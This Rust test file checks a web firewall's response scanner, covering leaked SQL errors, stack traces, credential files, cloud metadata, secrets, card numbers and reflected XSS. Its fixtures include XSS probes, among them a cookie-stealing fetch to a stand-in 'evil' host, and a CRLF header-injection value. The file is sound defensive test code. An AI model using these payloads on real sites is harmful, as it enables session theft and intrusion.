//! Tests for streaming HTTP Response-side leakage, DLP, and L2 Request–Response
//! semantic correlation (`wafi_semantic::response`, issue #147).

use wafi_semantic::response::{
    RequestTrace, ResponseCategory, ResponseConfig, ResponseFinding, ResponseScanner, inspect_body,
    inspect_headers, is_inspectable_content_type,
};
use wafi_semantic::{Language, LanguageSet, Tier};

/// Helper: feed `body` split across arbitrary chunk sizes (including 1-byte and
/// every split boundary) to verify the 256-byte tail overlap never misses a finding.
fn scan_chunked(
    cfg: &ResponseConfig,
    status: u16,
    ct: &[u8],
    body: &[u8],
    chunk_size: usize,
    trace: Option<RequestTrace<'_>>,
) -> Vec<ResponseFinding> {
    let mut out = Vec::new();
    let Some(mut scanner) = ResponseScanner::new(cfg, status, ct, trace) else {
        return out;
    };
    for chunk in body.chunks(chunk_size) {
        scanner.feed(chunk, &mut out);
    }
    scanner.finish(&mut out);
    out
}

#[test]
fn l0_content_type_gate_skips_binary_and_sse() {
    for skip in [
        b"image/png".as_slice(),
        b"image/jpeg",
        b"video/mp4",
        b"audio/mpeg",
        b"font/woff2",
        b"application/pdf",
        b"application/octet-stream",
        b"application/zip",
        b"application/gzip",
        b"text/event-stream",
        b"text/event-stream; charset=utf-8",
    ] {
        assert!(!is_inspectable_content_type(skip), "should skip {skip:?}");
        assert!(ResponseScanner::new(&ResponseConfig::default(), 200, skip, None).is_none());
    }

    for allow in [
        b"text/html; charset=utf-8".as_slice(),
        b"text/plain",
        b"application/json",
        b"application/problem+json",
        b"application/vnd.api+json",
        b"application/xml",
        b"application/soap+xml",
        b"application/javascript",
        b"",
    ] {
        assert!(
            is_inspectable_content_type(allow),
            "should inspect {allow:?}"
        );
    }
}

#[test]
fn l1_error_stack_source_os_and_cloud_metadata_leaks() {
    let cfg = ResponseConfig::default();

    let cases: &[(&str, ResponseCategory, &str)] = &[
        (
            "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server",
            ResponseCategory::SqlError,
            "resp.sql_error",
        ),
        (
            "ERROR:  syntax error at or near \"UNION\" LINE 1: SELECT * FROM users",
            ResponseCategory::SqlError,
            "resp.sql_error",
        ),
        (
            "ORA-00942: table or view does not exist",
            ResponseCategory::SqlError,
            "resp.sql_error",
        ),
        (
            "Traceback (most recent call last):\n  File \"/app/views.py\", line 42, in login\n    cur.execute(q)\n",
            ResponseCategory::StackTrace,
            "resp.stack_trace",
        ),
        (
            "java.lang.NullPointerException: null\n\tat com.example.Auth.login(Auth.java:88)\n\tat com.example.Web.handle(Web.java:41)\n",
            ResponseCategory::StackTrace,
            "resp.stack_trace",
        ),
        (
            "Fatal error: Uncaught Error: Call to undefined function foo() in /var/www/html/index.php on line 19",
            ResponseCategory::StackTrace,
            "resp.stack_trace",
        ),
        (
            "panic: runtime error: invalid memory address\ngoroutine 17 [running]:\nmain.handle()\n",
            ResponseCategory::StackTrace,
            "resp.stack_trace",
        ),
        (
            "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n",
            ResponseCategory::OsFileLeak,
            "resp.os_file_leak",
        ),
        (
            "; for 16-bit app support\r\n[fonts]\r\n[extensions]\r\n[mci extensions]\r\n",
            ResponseCategory::OsFileLeak,
            "resp.os_file_leak",
        ),
        (
            "APP_ENV=production\nAPP_KEY=base64:abcdef123456\nDB_PASSWORD=s3cr3tPass!\n",
            ResponseCategory::SourceLeak,
            "resp.dotenv_leak",
        ),
        (
            "<?php\nrequire_once 'config.php';\nfunction connect() { return new PDO($dsn); }\n",
            ResponseCategory::SourceLeak,
            "resp.source_leak",
        ),
        (
            "<title>phpinfo()</title><h1>PHP Version 8.2.10</h1>",
            ResponseCategory::SourceLeak,
            "resp.phpinfo_leak",
        ),
        (
            r#"{"Code":"Success","AccessKeyId":"ASIA9K2M4P7Q8R1S2T3U","SecretAccessKey":"abc","Token":"xyz"}"#,
            ResponseCategory::CloudMetadata,
            "resp.cloud_metadata",
        ),
    ];

    for &(body, want_cat, want_construct) in cases {
        // Test one-shot AND split into tiny 7-byte chunks to verify 256B tail overlap!
        for chunk_sz in [body.len().max(1), 7, 19] {
            let hits = scan_chunked(&cfg, 500, b"text/html", body.as_bytes(), chunk_sz, None);
            assert!(
                hits.iter()
                    .any(|f| f.category == want_cat && f.construct == want_construct),
                "chunk_sz={chunk_sz} missed {want_construct} on {body:?}: got {hits:?}"
            );
        }
    }
}

#[test]
fn l1_secrets_dlp_entropy_placeholder_and_jwt_exemption() {
    let cfg = ResponseConfig::default();

    // Real high-entropy credentials must trigger even when split across TCP chunks.
    let pem = concat!(
        "-----BEGIN RSA PRIVATE KEY-----\n",
        "MIIEowIBAAKCAQEA7V5k9p3mQ2xR8wN4bL1fH6jK0cT7yU9vW3zA5sD8gE2nM4qP1\n",
        "-----END RSA PRIVATE KEY-----\n"
    );
    let aws_real = "aws_key=AKIA9K4M7P2Q8R5S3T6U";
    let ghp_real = "token=ghp_7k9m2p4q8r5s3t6u1v0w2x4y6z8A9B1C3D5E";
    let stripe_real = "key=sk_live_9k4M7p2Q8r5S3t6U1v0W2x4Y6z8A9B";
    let db_uri = "postgres://admin:K9mP4qR8sT2vW6xY@db.prod.internal:5432/app";

    for (label, body, want_cat) in [
        ("PEM", pem, ResponseCategory::PrivateKey),
        ("AWS", aws_real, ResponseCategory::CloudSecret),
        ("GitHub", ghp_real, ResponseCategory::CloudSecret),
        ("Stripe", stripe_real, ResponseCategory::CloudSecret),
        ("DB URI", db_uri, ResponseCategory::CloudSecret),
    ] {
        let hits = scan_chunked(&cfg, 200, b"application/json", body.as_bytes(), 5, None);
        let finding = hits
            .iter()
            .find(|f| f.category == want_cat)
            .unwrap_or_else(|| panic!("{label} missed across 5-byte chunks: {hits:?}"));
        assert!(
            finding.matched_snippet.ends_with("***[redacted]"),
            "{label} secret snippet must be redacted for safe logging: {:?}",
            finding.matched_snippet
        );
        assert!(
            !finding.matched_snippet.contains("K9mP4qR8sT2vW6xY")
                && !finding.matched_snippet.contains("7k9m2p4q8r5s3t6u"),
            "{label} leaked raw secret material in snippet: {:?}",
            finding.matched_snippet
        );
    }

    // Placeholders, docs, and login JWTs must NOT false-positive (#147).
    for benign in [
        // AWS official documentation example key
        r#"{"example": "AKIAIOSFODNN7EXAMPLE"}"#,
        // Low-entropy placeholder GitHub token
        "ghp_000000000000000000000000000000000000",
        // Documentation PEM placeholder
        "-----BEGIN PRIVATE KEY-----\nYOUR_KEY_HERE...\n-----END PRIVATE KEY-----",
        // Local dev DB URI placeholder
        "postgres://postgres:password@localhost:5432/dev",
        // Legitimate /oauth/token JWT login response (explicitly excluded by #147)
        r#"{"access_token":"eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.signature","token_type":"Bearer","expires_in":3600}"#,
        // Normal HTML page mentioning "49" (never run blind `{{7*7}} -> 49` matching)
        "<html><body><h1>Order #49 confirmed</h1><p>Total: $49.00</p></body></html>",
    ] {
        let hits = inspect_body(&cfg, 200, b"application/json", benign.as_bytes(), None);
        assert!(hits.is_empty(), "false positive on {benign:?}: {hits:?}");
    }
}

#[test]
fn l1_pii_opt_in_requires_semantic_context_anchor() {
    // Default config has `enable_dlp_pii = false`.
    let card_json = r#"{"credit_card":"4532015112830366"}"#;
    assert!(
        inspect_body(
            &ResponseConfig::default(),
            200,
            b"application/json",
            card_json.as_bytes(),
            None
        )
        .is_empty()
    );

    let pii_cfg = ResponseConfig {
        enable_dlp_pii: true,
        ..ResponseConfig::default()
    };

    // With card context -> detected.
    let hits = inspect_body(
        &pii_cfg,
        200,
        b"application/json",
        card_json.as_bytes(),
        None,
    );
    assert!(hits.iter().any(|f| f.category == ResponseCategory::PiiCard));

    // Standard 4-4-4-4 grouped PAN -> detected.
    let grouped = b"Payment receipt: 4532-0151-1283-0366";
    let ghits = inspect_body(&pii_cfg, 200, b"text/plain", grouped, None);
    assert!(
        ghits
            .iter()
            .any(|f| f.category == ResponseCategory::PiiCard)
    );

    // Bare 16-digit order ID that happens to pass Luhn -> NOT flagged (zero 10% Luhn collision FP!).
    let order_id = br#"{"order_tracking_number":"4532015112830366","status":"shipped"}"#;
    assert!(
        inspect_body(&pii_cfg, 200, b"application/json", order_id, None).is_empty(),
        "order ID without card context must not FP"
    );

    // Valid ISO 7064 MOD 11-2 CN resident ID with context anchor -> detected & redacted.
    let cn_id = br#"{"id_card":"11010519491231002X"}"#;
    let id_hits = inspect_body(&pii_cfg, 200, b"application/json", cn_id, None);
    let id_f = id_hits
        .iter()
        .find(|f| f.category == ResponseCategory::PiiId)
        .expect("CN ID with context anchor should match");
    assert!(id_f.matched_snippet.ends_with("***[redacted]"));
    assert!(!id_f.matched_snippet.contains("19491231002X"));

    // Invalid checksum CN ID -> NOT flagged.
    let bad_cn_id = br#"{"id_card":"110105194912310029"}"#;
    assert!(inspect_body(&pii_cfg, 200, b"application/json", bad_cn_id, None).is_empty());
}

#[test]
fn l2_request_response_correlation_and_streaming_html_xss_context() {
    let cfg = ResponseConfig::default();

    // 1. Confirmed SQLi error.
    let sql_trace = RequestTrace::new(LanguageSet::single(Language::Sql), Tier::Medium);
    let sqli_hits = inspect_body(
        &cfg,
        500,
        b"text/html",
        b"SQLSTATE[42000]: Syntax error near ''",
        Some(sql_trace),
    );
    assert!(
        sqli_hits
            .iter()
            .any(|f| f.category == ResponseCategory::ConfirmedSqli && f.tier == Tier::High)
    );

    // 2. Confirmed LFI.
    let path_trace = RequestTrace::new(LanguageSet::single(Language::Path), Tier::Low);
    let lfi_hits = inspect_body(
        &cfg,
        200,
        b"text/plain",
        b"root:x:0:0:root:/root:/bin/sh\n",
        Some(path_trace),
    );
    assert!(
        lfi_hits
            .iter()
            .any(|f| f.category == ResponseCategory::ConfirmedLfi)
    );

    // 3. Confirmed RCE command output (`id` echo).
    let shell_trace = RequestTrace::new(LanguageSet::single(Language::Shell), Tier::Medium);
    let rce_hits = scan_chunked(
        &cfg,
        200,
        b"text/plain",
        b"output: uid=33(www-data) gid=33(www-data) groups=33(www-data)\n",
        6,
        Some(shell_trace),
    );
    assert!(
        rce_hits
            .iter()
            .any(|f| f.category == ResponseCategory::ConfirmedRce)
    );

    // 4. Confirmed SSRF internal service banner (Redis / IMDS).
    let ssrf_trace = RequestTrace::new(LanguageSet::single(Language::Ssrf), Tier::Medium);
    let ssrf_hits = inspect_body(
        &cfg,
        200,
        b"text/plain",
        b"# Server\r\nredis_version:7.2.4\r\n",
        Some(ssrf_trace),
    );
    assert!(
        ssrf_hits
            .iter()
            .any(|f| f.category == ResponseCategory::ConfirmedSsrf)
    );

    // 5. L2 Reflected XSS with true streaming HTML context state machine (#147):
    let probe = b"<script>alert(1)</script>";
    let xss_trace =
        RequestTrace::new(LanguageSet::single(Language::Xss), Tier::Medium).with_xss_probe(probe);

    // 5a. Reflected raw in HTML body across chunks -> Confirmed High!
    let live_html =
        b"<html><body><div class=\"q\">Hello <script>alert(1)</script></div></body></html>";
    let xss_hits = scan_chunked(&cfg, 200, b"text/html", live_html, 9, Some(xss_trace));
    assert!(
        xss_hits
            .iter()
            .any(|f| f.category == ResponseCategory::ConfirmedReflectedXss)
    );

    // 5b. Properly HTML-escaped -> NOT flagged!
    let escaped_html = b"<html><body>Hello &lt;script&gt;alert(1)&lt;/script&gt;</body></html>";
    assert!(inspect_body(&cfg, 200, b"text/html", escaped_html, Some(xss_trace)).is_empty());

    // 5c. Inside an HTML comment opened > 512 bytes earlier (proves streaming state from byte 0,
    //     not blind ±256B slicing!) -> NOT flagged!
    let mut commented = b"<html><body><!-- ".to_vec();
    commented.extend_from_slice(&vec![b'a'; 600]);
    commented.extend_from_slice(probe);
    commented.extend_from_slice(b" --></body></html>");
    assert!(
        inspect_body(&cfg, 200, b"text/html", &commented, Some(xss_trace)).is_empty(),
        "probe inside an outer HTML comment must not trigger reflected XSS"
    );

    // 6. Phase 3 header inspection.
    let hdr_hits = inspect_headers(
        &[
            ("X-Powered-By", b"PHP/8.1.2"),
            ("X-Custom", b"ok\r\nSet-Cookie: evil=1"),
        ],
        Tier::Low,
    );
    assert_eq!(hdr_hits.len(), 2);
    assert!(hdr_hits.iter().any(|h| h.construct == "resp.header_crlf"));
    assert!(
        hdr_hits
            .iter()
            .any(|h| h.construct == "resp.version_header")
    );
}

#[test]
fn prefix_scan_budget_stops_at_max_scan_bytes() {
    let cfg = ResponseConfig {
        max_scan_bytes: 1024,
        ..ResponseConfig::default()
    };
    let mut body = vec![b'a'; 2048];
    body.extend_from_slice(b"root:x:0:0:root:/root:/bin/bash\n");
    let mut scanner = ResponseScanner::new(&cfg, 200, b"text/plain", None).unwrap();
    let mut out = Vec::new();
    scanner.feed(&body, &mut out);
    assert_eq!(scanner.scanned_bytes(), 1024);
    assert!(out.is_empty());
}

#[test]
fn response_leak_scanning_stays_linear_and_reads_escaped_leaks() {
    let cfg = ResponseConfig::default();

    // Alert 1: O(N) on repeated `\tat ` without newlines (was O(N^2)).
    let dos = b"\tat ".repeat(16_384);
    let t0 = std::time::Instant::now();
    assert!(inspect_body(&cfg, 500, b"text/plain", &dos, None).is_empty());
    assert!(
        t0.elapsed() < std::time::Duration::from_millis(100),
        "Java stack frame scan took {:?}",
        t0.elapsed()
    );

    // Alert 2: RFC 8259 JSON-escaped PEM key, Python/Java stack traces, PHP source, and IMDS.
    let json_pem = br#"{"private_key":"-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7\n-----END PRIVATE KEY-----\n"}"#;
    let pem_hits = inspect_body(&cfg, 200, b"application/json", json_pem, None);
    assert!(
        pem_hits
            .iter()
            .any(|f| f.category == ResponseCategory::PrivateKey)
    );

    let json_py = br#"{"err":"Traceback (most recent call last):\n  File \"/app/views.py\", line 42, in login"}"#;
    assert!(
        inspect_body(&cfg, 500, b"application/json", json_py, None)
            .iter()
            .any(|f| f.category == ResponseCategory::StackTrace)
    );

    let json_java = br#"{"err":"NPE\n\tat com.acme.Auth.login(Auth.java:88)\n\tat com.acme.Web.handle(Web.java:41)"}"#;
    assert!(
        inspect_body(&cfg, 500, b"application/json", json_java, None)
            .iter()
            .any(|f| f.category == ResponseCategory::StackTrace)
    );

    let json_php = br#"{"src":"<?php\nfunction connect() { return new PDO($d); }"}"#;
    assert!(
        inspect_body(&cfg, 200, b"application/json", json_php, None)
            .iter()
            .any(|f| f.category == ResponseCategory::SourceLeak)
    );

    let json_imds = br#"{"body":"{\"AccessKeyId\":\"ASIA9K2M4P7Q8R1S2T3U\",\"SecretAccessKey\":\"s3cr3t\",\"Token\":\"tok\"}"}"#;
    let imds_hits = inspect_body(&cfg, 200, b"application/json", json_imds, None);
    let imds_f = imds_hits
        .iter()
        .find(|f| f.category == ResponseCategory::CloudMetadata)
        .expect("JSON-escaped IMDS must match");
    // Alert 5: CloudMetadata, dotenv, /etc/shadow, and /proc/self/environ must redact secrets.
    assert!(imds_f.matched_snippet.ends_with("***[redacted]"));
    assert!(!imds_f.matched_snippet.contains("ASIA9K2M4P7Q8R1S2T3U"));

    let dotenv = b"DB_PASSWORD=ProdSecret99!\nAPP_KEY=base64:abcdef123456\n";
    let dotenv_f = inspect_body(&cfg, 200, b"text/plain", dotenv, None)
        .into_iter()
        .find(|f| f.construct == "resp.dotenv_leak")
        .expect("dotenv leak must match");
    assert!(dotenv_f.matched_snippet.ends_with("***[redacted]"));
    assert!(!dotenv_f.matched_snippet.contains("ProdSecret99!"));

    let shadow = b"root:$6$saltsalt$hashedpasswordvalue:19000:0:99999:7:::\n";
    let shadow_f = inspect_body(&cfg, 200, b"text/plain", shadow, None)
        .into_iter()
        .find(|f| f.category == ResponseCategory::OsFileLeak)
        .expect("/etc/shadow must match");
    assert!(shadow_f.matched_snippet.ends_with("***[redacted]"));
    assert!(!shadow_f.matched_snippet.contains("saltsalt"));

    let environ = b"SECRET_API_KEY=TopSecretEnv123\0PATH=/usr/bin\0HOME=/root\0";
    let env_f = inspect_body(&cfg, 200, b"text/plain", environ, None)
        .into_iter()
        .find(|f| f.category == ResponseCategory::OsFileLeak)
        .expect("/proc/self/environ must match");
    assert_eq!(env_f.matched_snippet, "***[redacted]");

    // Alert 3: Earlier decoy anchors must not blind real RCE / LFI / stack / source leaks.
    let shell_trace = RequestTrace::new(LanguageSet::single(Language::Shell), Tier::Medium);
    let decoy_rce = b"<a href=\"?uid=1\">back</a><pre>uid=0(root) gid=0(root)</pre>";
    assert!(
        inspect_body(&cfg, 200, b"text/html", decoy_rce, Some(shell_trace))
            .iter()
            .any(|f| f.category == ResponseCategory::ConfirmedRce)
    );
    let decoy_passwd = b"ref=root:x:0:0:x\nroot:x:0:0:root:/root:/bin/bash\n";
    assert!(
        inspect_body(&cfg, 200, b"text/plain", decoy_passwd, None)
            .iter()
            .any(|f| f.category == ResponseCategory::OsFileLeak)
    );
    let decoy_php = b"<?phpX ?> <?php function db() { return new PDO($d); }";
    assert!(
        inspect_body(&cfg, 200, b"text/plain", decoy_php, None)
            .iter()
            .any(|f| f.category == ResponseCategory::SourceLeak)
    );

    // Alert 4: HTML5 `--!>`, attribute `<!--`, trailing `<!--`, mid-probe `>`, generic `on<alpha>=`/JS sinks.
    let probe_close = b"--!><script>alert(1)</script>";
    let trace_close = RequestTrace::new(LanguageSet::single(Language::Xss), Tier::Medium)
        .with_xss_probe(probe_close);
    assert!(
        inspect_body(
            &cfg,
            200,
            b"text/html",
            b"<html><!-- comment --!><script>alert(1)</script></html>",
            Some(trace_close)
        )
        .iter()
        .any(|f| f.category == ResponseCategory::ConfirmedReflectedXss)
    );

    let probe_trail = b"<img src=x onerror=alert(1)><!--";
    let trace_trail = RequestTrace::new(LanguageSet::single(Language::Xss), Tier::Medium)
        .with_xss_probe(probe_trail);
    assert!(
        inspect_body(
            &cfg,
            200,
            b"text/html",
            b"<html><body><div data-x=<!--><img src=x onerror=alert(1)><!--</body></html>",
            Some(trace_trail)
        )
        .iter()
        .any(|f| f.category == ResponseCategory::ConfirmedReflectedXss)
    );

    let probe_attr = b"\" onfocus=prompt(1)>x";
    let trace_attr = RequestTrace::new(LanguageSet::single(Language::Xss), Tier::Medium)
        .with_xss_probe(probe_attr);
    assert!(
        inspect_body(
            &cfg,
            200,
            b"text/html",
            b"<a href=\"\" onfocus=prompt(1)>x\">link</a>",
            Some(trace_attr)
        )
        .iter()
        .any(|f| f.category == ResponseCategory::ConfirmedReflectedXss)
    );

    let probe_js = b"';fetch('//evil/?c='+document.cookie);//";
    let trace_js = RequestTrace::new(LanguageSet::single(Language::Xss), Tier::Medium)
        .with_xss_probe(probe_js);
    assert!(
        inspect_body(
            &cfg,
            200,
            b"text/html",
            b"<script>var q='';fetch('//evil/?c='+document.cookie);//';</script>",
            Some(trace_js)
        )
        .iter()
        .any(|f| f.category == ResponseCategory::ConfirmedReflectedXss)
    );

    // Alert 6: Card PAN after 4-digit year, Amex 4-6-5, Mastercard 2221-2720.
    let pii_cfg = ResponseConfig {
        enable_dlp_pii: true,
        ..ResponseConfig::default()
    };
    for card_sample in [
        b"Payment 2026 4532-0151-1283-0366".as_slice(),
        b"amex: 3782-822463-10005",
        b"mastercard: 2221-0000-0000-0009",
    ] {
        assert!(
            inspect_body(&pii_cfg, 200, b"text/plain", card_sample, None)
                .iter()
                .any(|f| f.category == ResponseCategory::PiiCard),
            "missed card in {card_sample:?}"
        );
    }

    // Alert 7: Fail-closed L0 Content-Type gate on comma-folded / CFWS / malformed headers.
    for fail_closed_ct in [
        b"image/png, text/html".as_slice(),
        b"application/json, text/html",
        b"application/octet-stream; x=\"a, text/html\"",
        b"(x)text/html",
        b"text / html",
        b"text/html, text/plain",
    ] {
        assert!(
            is_inspectable_content_type(fail_closed_ct),
            "should fail closed on {fail_closed_ct:?}"
        );
    }
    let trace_script = RequestTrace::new(LanguageSet::single(Language::Xss), Tier::Medium)
        .with_xss_probe(b"<script>alert(1)</script>");
    assert!(
        inspect_body(
            &cfg,
            200,
            b"text/html, text/plain",
            b"<html><script>alert(1)</script></html>",
            Some(trace_script)
        )
        .iter()
        .any(|f| f.category == ResponseCategory::ConfirmedReflectedXss)
    );

    // Alert 8: High-tier SourceLeak must not be masked by Medium directory_listing.
    let high_cfg = ResponseConfig {
        min_tier: Tier::High,
        ..ResponseConfig::default()
    };
    let dir_plus_php =
        b"<title>Index of /</title>Parent Directory <?php function db() { return new PDO($d); }";
    assert!(
        inspect_body(&high_cfg, 200, b"text/html", dir_plus_php, None)
            .iter()
            .any(|f| f.construct == "resp.source_leak" && f.tier == Tier::High)
    );

    // Alert 9: Cross-chunk Azure IMDS, Java stack frames > 256B apart, and /proc/self/environ.
    let azure_chunked = format!(
        r#"{{"compute":{{"azEnvironment":"AzurePublicCloud","pad":"{}","subscriptionId":"1111","vmId":"2222"}}}}"#,
        "x".repeat(1500)
    );
    assert!(
        scan_chunked(
            &cfg,
            200,
            b"application/json",
            azure_chunked.as_bytes(),
            512,
            None
        )
        .iter()
        .any(|f| f.category == ResponseCategory::CloudMetadata)
    );
    let java_spread = format!(
        "Err\n\tat com.a.Foo.m(Foo.java:10)\n{}\n\tat com.b.Bar.n(Bar.java:20)\n",
        "x".repeat(600)
    );
    assert!(
        scan_chunked(&cfg, 500, b"text/plain", java_spread.as_bytes(), 256, None)
            .iter()
            .any(|f| f.category == ResponseCategory::StackTrace)
    );
    // Single Java frame across chunk boundary must NOT double-count as 2 frames.
    let java_one = b"prefix \tat com.a.Foo.m(Foo.java:10)\n trailing benign text";
    assert!(
        scan_chunked(&cfg, 500, b"text/plain", java_one, 17, None)
            .iter()
            .all(|f| f.category != ResponseCategory::StackTrace)
    );

    // Alert 10: Single-space PostgreSQL error and PHP html_errors = On formats.
    assert!(
        inspect_body(
            &cfg,
            500,
            b"text/plain",
            b"ERROR: syntax error at or near \"UNION\"",
            None
        )
        .iter()
        .any(|f| f.category == ResponseCategory::SqlError)
    );
    assert!(
        inspect_body(
            &cfg,
            500,
            b"text/html",
            b"<br />\n<b>Fatal error</b>:  Uncaught Error: foo() in <b>/var/www/app.php</b> on line <b>19</b><br />",
            None
        )
        .iter()
        .any(|f| f.category == ResponseCategory::StackTrace)
    );
    assert!(
        inspect_body(
            &cfg,
            500,
            b"text/html",
            b"<br />\n<b>Warning</b>:  mysqli_query(): err in <b>/var/www/db.php</b> on line <b>12</b>",
            None
        )
        .iter()
        .any(|f| f.category == ResponseCategory::SqlError)
    );

    // Alert 11: One-shot inspect_body scans head+tail when body exceeds max_scan_bytes.
    let mut padded = vec![b' '; 70_000];
    padded.extend_from_slice(b"root:x:0:0:root:/root:/bin/bash\n");
    assert!(
        inspect_body(&cfg, 200, b"text/plain", &padded, None)
            .iter()
            .any(|f| f.category == ResponseCategory::OsFileLeak)
    );

    // R2 Alert 1: L2 ConfirmedLfi and ConfirmedSsrf must never log unredacted secrets.
    let path_trace = RequestTrace::new(LanguageSet::single(Language::Path), Tier::Medium);
    let lfi_env = inspect_body(&cfg, 200, b"text/plain", dotenv, Some(path_trace));
    let lfi_env_f = lfi_env
        .iter()
        .find(|f| f.category == ResponseCategory::ConfirmedLfi)
        .expect("ConfirmedLfi must fire on .env");
    assert_eq!(lfi_env_f.matched_snippet, "***[redacted]");
    let lfi_proc = inspect_body(&cfg, 200, b"text/plain", environ, Some(path_trace));
    let lfi_proc_f = lfi_proc
        .iter()
        .find(|f| f.category == ResponseCategory::ConfirmedLfi)
        .expect("ConfirmedLfi must fire on /proc/self/environ");
    assert_eq!(lfi_proc_f.matched_snippet, "***[redacted]");
    let ssrf_trace = RequestTrace::new(LanguageSet::single(Language::Ssrf), Tier::Medium);
    let ssrf_imds = inspect_body(
        &cfg,
        200,
        b"application/json",
        br#"{"AccessKeyId":"ASIA9K2M4P7Q8R1S2T3U","SecretAccessKey":"wJalrXUtnFEMI","Token":"tok"}"#,
        Some(ssrf_trace),
    );
    let ssrf_f = ssrf_imds
        .iter()
        .find(|f| f.category == ResponseCategory::ConfirmedSsrf)
        .expect("ConfirmedSsrf must fire on AWS IMDS");
    assert_eq!(ssrf_f.matched_snippet, "***[redacted]");

    // R2 Alert 2: HTML comment opened in head and closed in skipped middle gap must not poison tail.
    let mut split_html = b"<html><body>".to_vec();
    split_html.resize(32_000, b' ');
    split_html.extend_from_slice(b"<!-- ");
    split_html.resize(32_800, b' ');
    split_html.extend_from_slice(b"-->");
    split_html.resize(69_900, b' ');
    split_html.extend_from_slice(b"<div><script>alert(1)</script></div></body></html>");
    let xss_tail_trace = RequestTrace::new(LanguageSet::single(Language::Xss), Tier::Medium)
        .with_xss_probe(b"<script>alert(1)</script>");
    assert!(
        inspect_body(&cfg, 200, b"text/html", &split_html, Some(xss_tail_trace))
            .iter()
            .any(|f| f.category == ResponseCategory::ConfirmedReflectedXss)
    );

    // R2 Alert 3: Short Ed25519 PEM key followed by `"example"` in adjacent JSON field must still fire.
    let ed25519_json = br#"{"private_key":"-----BEGIN PRIVATE KEY-----\nMC4CAQAwBQYDK2VwBCIEINTuctv5E1hK1bbY8fdp+K06/nwoy/2HH7a6x7a9y4nM\n-----END PRIVATE KEY-----\n","client_email":"bot@example.com"}"#;
    assert!(
        inspect_body(&cfg, 200, b"application/json", ed25519_json, None)
            .iter()
            .any(|f| f.category == ResponseCategory::PrivateKey)
    );

    // R2 Alert 4: PHP json_encode escaped `:\/\/` DB credential URI must fire and redact.
    let php_dsn = br#"{"dsn":"postgres:\/\/admin:Tr0ub4dor9!@db.prod.internal:5432\/app"}"#;
    let dsn_hits = inspect_body(&cfg, 200, b"application/json", php_dsn, None);
    let dsn_f = dsn_hits
        .iter()
        .find(|f| f.construct == "resp.db_credential_uri")
        .expect("PHP json_encode escaped DB URI must match");
    assert!(dsn_f.matched_snippet.ends_with("***[redacted]"));
    assert!(!dsn_f.matched_snippet.contains("Tr0ub4dor9!"));
}
